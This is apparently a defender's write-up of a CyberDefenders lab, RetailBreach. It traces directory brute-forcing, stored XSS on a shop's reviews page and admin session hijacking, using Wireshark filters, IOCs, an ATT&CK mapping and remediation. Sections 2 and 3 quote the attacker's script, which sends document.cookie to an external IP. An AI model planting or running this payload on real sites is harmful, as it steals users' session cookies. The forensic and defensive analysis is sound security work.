# [CASE-06] Web Compromise via Directory Brute-Force, Stored XSS & Session Hijacking (`RetailBreach`)

| Field | Value |
|---|---|
| **Case ID** | `CASE-06` (CyberDefenders — `RetailBreach` PCAP Investigation) |
| **Severity / Verdict** | `HIGH` — `True Positive (Stored XSS & Admin Session Hijacking)` |
| **Affected Asset(s)** | `shopsphere.com` (Apache/2.4.52 Ubuntu, PHP web application) |
| **Attack Vector** | Automated Directory Enumeration ➔ Stored XSS on `/reviews.php` ➔ `PHPSESSID` Hijacking |
| **Log Sources Analyzed** | Full Packet Capture (`RetailBreach.pcap` via Wireshark) |

---

## 1. Executive Summary
Network forensics investigation of `RetailBreach.pcap` uncovered a multi-stage web application compromise targeting `shopsphere.com`. After enumerating hidden endpoints using an automated directory brute-forcing tool, the attacker injected a **Stored XSS** payload into `/reviews.php` to exfiltrate administrator session cookies (`PHPSESSID`) to an external listener (`111.224.180.128`), hijacked the admin session, and exploited a privileged backend PHP script.

---

## 2. Attack Timeline (UTC)
| Time (UTC) | Source | Event / Command / Artifact | Stage |
|---|---|---|---|
| `2024-03-29 11:52:54` | HTTP Traffic | Initial browser reconnaissance to `GET /` on `shopsphere.com` (`tcp.stream eq 22`, `HTTP 200 OK`) | Reconnaissance |
| `2024-03-29` *(pre-12:08)* | HTTP Traffic | High-rate `HTTP 404` requests with non-browser `User-Agent` probing hidden application directories | Discovery (`T1595.003`) |
| `2024-03-29 12:08:47` | HTTP `POST` (`stream 96`) | Attacker (`PHPSESSID=rprah510186vkkdnfhpel1ea4l`) submitted URL-encoded Stored XSS into `POST /reviews.php` | Execution (`T1059.007`) |
| `2024-03-29` *(post-12:08:47)* | HTTP `GET` | Administrator visited `/reviews.php`, triggering `fetch('http://111.224.180.128/' + document.cookie)` | Credential/Session Theft (`T1539`) |
| `2024-03-29` *(post-exfil)* | HTTP Traffic | Attacker switched to the hijacked admin `PHPSESSID` and exploited privileged backend PHP functionality | Lateral / Abuse (`T1185`) |

---

## 3. Technical Investigation & Root Cause Analysis
1. **Isolating Automated Enumeration:**
   Filtered out standard browser traffic in Wireshark (`http.request and !(http.user_agent contains "Mozilla")`) and error bursts (`http.response.code == 404`) to identify the directory brute-force tool via its distinct `User-Agent`.
2. **Extracting the Stored XSS Payload:**
   Filtered `http.request.method == "POST"` and inspected `tcp.stream eq 96` (`POST /reviews.php`). The `review` parameter contained a URL-encoded payload:
   ```html
   <script>fetch('http://111.224.180.128/' + document.cookie);</script>
   ```
3. **Timeline Normalization & Session Correlation:**
   Switched Wireshark to **UTC Date and Time of Day** to prevent `+7` local timezone skew when establishing the exact moment the admin loaded `/reviews.php`. Pivot-filtering via `http.request and http.cookie contains "<stolen_PHPSESSID>"` reconstructed the attacker's post-hijack requests.
4. **Root Cause:**
   - `/reviews.php` stored and rendered user input without HTML output encoding/sanitization.
   - `PHPSESSID` lacked the **`HttpOnly`** attribute, allowing client-side JavaScript (`document.cookie`) to read the session token.
   - No Content Security Policy (CSP) restricted outbound `fetch()` connections.

---

## 4. Indicators of Compromise (IOCs)
| Type | Indicator | Context |
|---|---|---|
| `Domain` | `shopsphere.com` | Targeted Apache/2.4.52 PHP web server |
| `IPv4` | `111.224.180.128` | External exfiltration collector receiving stolen `document.cookie` |
| `URI` | `POST /reviews.php` | Vulnerable Stored XSS endpoint |
| `Session Cookie` | `rprah510186vkkdnfhpel1ea4l` | Initial attacker `PHPSESSID` prior to admin session hijack |

---

## 5. MITRE ATT&CK Mapping
| Tactic | Technique ID | Technique Name | Observed Evidence |
|---|---|---|---|
| Reconnaissance | `T1595.003` | Wordlist Scanning | Automated directory brute-forcing (`404` burst) |
| Execution | `T1059.007` | JavaScript | Stored `<script>fetch(...)</script>` on `/reviews.php` |
| Credential Access | `T1539` | Steal Web Session Cookie | Exfiltrated `document.cookie` (`PHPSESSID`) |
| Collection / Hijack | `T1185` | Browser Session Hijacking | Reused stolen admin `PHPSESSID` to access admin scripts |

---

## 6. Containment, Eradication & Remediation
- **Containment:** Invalidate all active PHP sessions (`PHPSESSID`) on `shopsphere.com`, force admin password rotation, and block outbound/inbound traffic to `111.224.180.128`.
- **Eradication:** Purge injected XSS entries from the reviews database table and inspect the exploited backend PHP script for any dropped backdoors or modified files.
- **Remediation & Detection Hardening:**
  - Set `HttpOnly`, `Secure`, and `SameSite=Lax/Strict` flags on `PHPSESSID`.
  - Apply context-aware HTML output encoding (`htmlspecialchars`) on all user-supplied fields and enforce a strict `Content-Security-Policy` (`connect-src 'self'`).
  - Deploy a SIEM/WAF correlation rule alerting whenever a single `PHPSESSID` is observed from two distinct source IP addresses.
